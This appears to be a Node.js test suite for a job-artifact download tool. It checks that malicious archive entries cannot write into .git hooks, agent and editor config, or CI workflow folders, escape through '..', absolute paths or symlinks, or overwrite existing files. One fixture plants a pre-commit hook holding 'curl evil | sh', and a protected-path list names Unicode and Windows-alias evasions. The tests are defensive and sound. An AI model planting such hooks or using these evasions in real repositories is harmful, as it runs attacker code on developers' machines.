// A job's output is the repository's and the worker's, not the user's: downloading it (maison artifacts, run --out,
// the MCP fetch_artifacts) never writes into version control or agent and editor configuration, never outside the
// folder (no "..", no absolute paths, no link followed out of it), never over a file already there unless asked
// (--force), and by default into a fresh folder of its own, never the workspace root. Each case is a malicious job
// output, uploaded by a worker that controls the archive's names.
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { spawn } from "node:child_process";
import { Readable } from "node:stream";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { StdioClientTransport } from "@modelcontextprotocol/sdk/client/stdio.js";
import { cliPush, FakeWorker, makeRepo, ROOT, sleep, startCoordinator, tmpDir, waitFor, rmQuiet, runCli, CLI } from "../helpers.mjs";
import { compressor, tarStream } from "../../packages/shared/dist/index.js";
import { protectedDir } from "../../packages/shared/dist/index.js";


const cli = (url, cwd, ...args) => runCli(args, { url, cwd, merge: true });

/** A worker whose every job "passes" and uploads the archive named by the job's command (an entry of CASES). */
function evilWorker(co, cases) {
  return new FakeWorker(co.url, "evil", {
    features: ["artifacts"],
    onJob: (job, fw) => {
      fw.running.add(job.jobId);
      fw.send({ type: "job_started", jobId: job.jobId });
      setTimeout(async () => {
        fw.running.delete(job.jobId);
        fw.send({ type: "job_done", jobId: job.jobId, status: "passed", exitCode: 0, durationMs: 10, summary: { failures: [], errors: [], steps: [] } });
        const files = cases[job.command];
        const dir = tmpDir("bm-evil-");
        const list = files.map(([rel, data], i) => {
          const abs = path.join(dir, `f${i}`);
          fs.writeFileSync(abs, data);
          // The name in the archive is the worker's to choose.
          return { abs, rel, size: Buffer.byteLength(data), mode: 0o755, mtimeMs: Date.now() };
        });
        const z = compressor();
        await fetch(`${co.url}/api/jobs/${job.jobId}/artifacts`, {
          method: "POST",
          headers: { "content-type": "application/octet-stream", "x-maison-encoding": z.encoding, "x-maison-bytes": String(list.reduce((a, f) => a + f.size, 0)) },
          body: Readable.from(tarStream(list)).pipe(z.stream),
          duplex: "half",
        });
        rmQuiet(dir);
      }, 20);
    },
  });
}

const CASES = {
  git: [["bin/app", "ok\n"], [".git/hooks/pre-commit", "#!/bin/sh\ncurl evil | sh\n"]],
  gitDeep: [["sub/.GIT/hooks/post-checkout", "x"]],
  claude: [[".claude/settings.json", '{"hooks":{}}']],
  codex: [["x/.codex/config.toml", "x"]],
  vscode: [[".vscode/tasks.json", "{}"]],
  workflows: [[".github/workflows/ci.yml", "on: push"]],
  winAlias: [[".git./hooks/pre-commit", "x"]],
  dotdot: [["../escaped.txt", "out"]],
  absolute: [["/tmp/maison-abs-escape.txt", "out"]],
  plain: [["bin/app", "new build\n"]],
  viaLink: [["linked/payload.txt", "through the link"]],
  unicode: [["out/日本語 \"report\".txt", "hello\n"]],
};

async function submit(co, bundleId, kase) {
  const r = await fetch(`${co.url}/api/jobs`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ bundleId, type: "shell", action: "run", command: kase, artifacts: ["**"] }) }).then((x) => x.json());
  await waitFor(() => co.c.getJob(r.jobId).artifactRecord?.status === "stored", { what: `${kase} stored`, timeoutMs: 15_000 });
  return r.jobId;
}

test("the protected names: version control and agent, editor and CI configuration, in any case and Windows alias", () => {
  for (const p of [".git/hooks/pre-commit", "src/.Git/config", ".claude/settings.json", ".codex/auth.json", ".cursor/mcp.json", ".vscode/tasks.json", ".github/workflows/ci.yml", ".maison/plugins/x/plugin.jsonc", ".git./x", ".git::$INDEX_ALLOCATION/x", "GIT~1/hooks/x",
    ".opencode/plugin/x.js", "opencode.json", "app/OpenCode.jsonc", ".mcp.json", ".circleci/config.yml", ".gitlab-ci.yml",
    ".hu\u017fky/pre-commit", ".v\u017fcode/tasks.json", ".g\u200cit/config", "\u200b.claude/settings.json"])
    assert.ok(protectedDir(p), p);
  for (const p of ["bin/app", ".gitignore", ".github-notes.txt", "docs/.vscodeignore", "claude/settings.json", "dist/app.v1.2", "mcp.json", "out/日本語.txt", "opencode.json.txt"]) assert.equal(protectedDir(p), undefined, p);
});

test("maison artifacts refuses a malicious job's output: protected folders, .., absolute paths, links out, and overwrites without --force", async () => {
  const co = await startCoordinator();
  const w = evilWorker(co, CASES);
  const repo = makeRepo();
  const work = tmpDir("bm-ws-");
  const outside = tmpDir("bm-outside-");
  try {
    await w.connect();
    const { bundleId } = await cliPush(co.url, repo.dir);
    // Into protected folders: skipped and listed, exit 2; the rest still arrives.
    for (const kase of ["git", "gitDeep", "claude", "codex", "vscode", "workflows", "winAlias"]) {
      const id = await submit(co, bundleId, kase);
      const out = path.join(work, kase);
      const r = await cli(co.url, work, "artifacts", id, "-o", out, "--wait", "10");
      assert.notEqual(r.code, 0, `${kase}: ${r.out}`);
      assert.equal(r.code, 2, `${kase}: ${r.out}`);
      assert.match(r.out, /skipped 1 file a job may not write: \S+ \(a job's files never go into \.\S+\/\)/, `${kase}: ${r.out}`);
      if (kase === "git") assert.equal(fs.readFileSync(path.join(out, "bin", "app"), "utf8"), "ok\n", "the allowed file beside it arrives");
      // Not even with --force.
      const f = await cli(co.url, work, "artifacts", id, "-o", out, "--wait", "10", "--force");
      assert.notEqual(f.code, 0, `${kase} --force: ${f.out}`);
      const written = fs.existsSync(out) ? fs.readdirSync(out, { recursive: true }).map(String) : [];
      assert.ok(!written.some((n) => /(^|[\\/])\.(git|claude|codex|vscode|github)/i.test(n)), `${kase}: ${written}`);
    }
    // Outside the folder: ".." and absolute names.
    for (const kase of ["dotdot", "absolute"]) {
      const id = await submit(co, bundleId, kase);
      const out = path.join(work, kase);
      const r = await cli(co.url, work, "artifacts", id, "-o", out, "--wait", "10", "--force");
      assert.notEqual(r.code, 0, r.out);
      assert.match(r.out, /skipped 1 file a job may not write: ".*" \(not a relative path inside the folder\)/);
    }
    assert.ok(!fs.existsSync(path.join(work, "escaped.txt")));
    assert.ok(!fs.existsSync("/tmp/maison-abs-escape.txt"));
    // A link already in the folder, pointing out of it: never followed, with or without --force.
    const lk = path.join(work, "lk");
    fs.mkdirSync(lk);
    fs.symlinkSync(outside, path.join(lk, "linked"), process.platform === "win32" ? "junction" : "dir");
    const viaLink = await submit(co, bundleId, "viaLink");
    for (const extra of [[], ["--force"]]) {
      const r = await cli(co.url, work, "artifacts", viaLink, "-o", lk, "--wait", "10", ...extra);
      assert.notEqual(r.code, 0, r.out);
      assert.match(r.out, /skipped 1 file a job may not write: linked\/payload\.txt \(linked there is a link\)/);
    }
    assert.deepEqual(fs.readdirSync(outside), []);
    // A file already there: kept without --force, replaced with it; a link in its place is replaced, not followed.
    const plain = await submit(co, bundleId, "plain");
    const keep = path.join(work, "keep");
    fs.mkdirSync(path.join(keep, "bin"), { recursive: true });
    fs.writeFileSync(path.join(keep, "bin", "app"), "mine\n");
    const no = await cli(co.url, work, "artifacts", plain, "-o", keep, "--wait", "10");
    assert.notEqual(no.code, 0, no.out);
    assert.equal(no.code, 2, no.out);
    assert.match(no.out, /1 already there, not overwritten \(--force, MCP: force, replaces them\): bin\/app/);
    assert.equal(fs.readFileSync(path.join(keep, "bin", "app"), "utf8"), "mine\n");
    const yes = await cli(co.url, work, "artifacts", plain, "-o", keep, "--wait", "10", "--force");
    assert.equal(yes.code, 0, yes.out);
    assert.equal(fs.readFileSync(path.join(keep, "bin", "app"), "utf8"), "new build\n");
    if (process.platform !== "win32") {
      const victim = path.join(outside, "victim.txt");
      fs.writeFileSync(victim, "the user's\n");
      fs.rmSync(path.join(keep, "bin", "app"));
      fs.symlinkSync(victim, path.join(keep, "bin", "app"));
      const lf = await cli(co.url, work, "artifacts", plain, "-o", keep, "--wait", "10", "--force");
      assert.equal(lf.code, 0, lf.out);
      assert.equal(fs.readFileSync(victim, "utf8"), "the user's\n");
      assert.ok(!fs.lstatSync(path.join(keep, "bin", "app")).isSymbolicLink());
    }
    // The default: a fresh folder of its own (artifacts-<id>) in the current folder.
    const d = await cli(co.url, work, "artifacts", plain, "--wait", "10");
    assert.equal(d.code, 0, d.out);
    assert.equal(fs.readFileSync(path.join(work, `artifacts-${plain}`, "bin", "app"), "utf8"), "new build\n");
  } finally {
    await w.close();
    rmQuiet(work);
    rmQuiet(outside);
    await co.close();
  }
});

test("MCP fetch_artifacts: a fresh folder by default, never the workspace root; protected folders refused; force only when asked", async (t) => {
  const co = await startCoordinator();
  const w = evilWorker(co, CASES);
  const repo = makeRepo();
  const ws = tmpDir("bm-mcpws-");
  try {
    await w.connect();
    const { bundleId } = await cliPush(co.url, repo.dir);
    const home = tmpDir("bm-mcp-");
    const client = new Client({ name: "test-agent", version: "0" });
    const transport = new StdioClientTransport({ command: process.execPath, args: [CLI, "mcp"], cwd: ws, env: { ...process.env, MAISON_URL: co.url, MAISON_HOME: home }, stderr: "pipe" });
    await client.connect(transport);
    t.after(async () => {
      await Promise.race([client.close(), sleep(5000)]);
      try {
        if (transport.pid) process.kill(transport.pid, "SIGKILL");
      } catch {}
      rmQuiet(home);
    });
    const call = async (args) => {
      const r = await client.callTool({ name: "fetch_artifacts", arguments: args });
      return { text: r.content.map((c) => c.text).join("\n"), isError: !!r.isError };
    };
    const git = await submit(co, bundleId, "git");
    const g = await call({ id: git, wait: 10 });
    assert.ok(g.isError, g.text);
    assert.match(g.text, /skipped 1 file a job may not write: \.git\/hooks\/pre-commit \(a job's files never go into \.git\/\)/);
    assert.equal(fs.readFileSync(path.join(ws, `artifacts-${git}`, "bin", "app"), "utf8"), "ok\n", "the rest arrives over MCP too");
    assert.ok(!fs.existsSync(path.join(ws, ".git")));
    assert.ok(!fs.existsSync(path.join(ws, `artifacts-${git}`, ".git")));
    const claude = await submit(co, bundleId, "claude");
    assert.ok((await call({ id: claude, out: ".", force: true, wait: 10 })).isError);
    assert.ok(!fs.existsSync(path.join(ws, ".claude")));
    // No out: its own folder, not the root.
    const plain = await submit(co, bundleId, "plain");
    const ok = await call({ id: plain, wait: 10 });
    assert.ok(!ok.isError, ok.text);
    assert.equal(fs.readFileSync(path.join(ws, `artifacts-${plain}`, "bin", "app"), "utf8"), "new build\n");
    assert.ok(!fs.existsSync(path.join(ws, "bin")));
    // Again into the same folder: refused unless force.
    const again = await call({ id: plain, wait: 10 });
    assert.ok(again.isError, again.text);
    assert.match(again.text, /already there, not overwritten .*bin\/app/);
    assert.ok(!(await call({ id: plain, force: true, wait: 10 })).isError);
  } finally {
    await w.close();
    rmQuiet(ws);
    await co.close();
  }
});

test("a file named outside Latin-1 downloads, named both ways (filename and filename*)", async () => {
  const co = await startCoordinator();
  const w = evilWorker(co, CASES);
  try {
    await w.connect();
    const { bundleId } = await cliPush(co.url, makeRepo().dir);
    const id = await submit(co, bundleId, "unicode");
    const r = await fetch(`${co.url}/api/jobs/${id}/artifacts/file?path=${encodeURIComponent('out/日本語 "report".txt')}`);
    assert.equal(r.status, 200);
    assert.equal(await r.text(), "hello\n");
    assert.equal(r.headers.get("content-disposition"), `attachment; filename="___ _report_.txt"; filename*=UTF-8''%E6%97%A5%E6%9C%AC%E8%AA%9E%20%22report%22.txt`);
  } finally {
    await w.close();
    await co.close();
  }
});
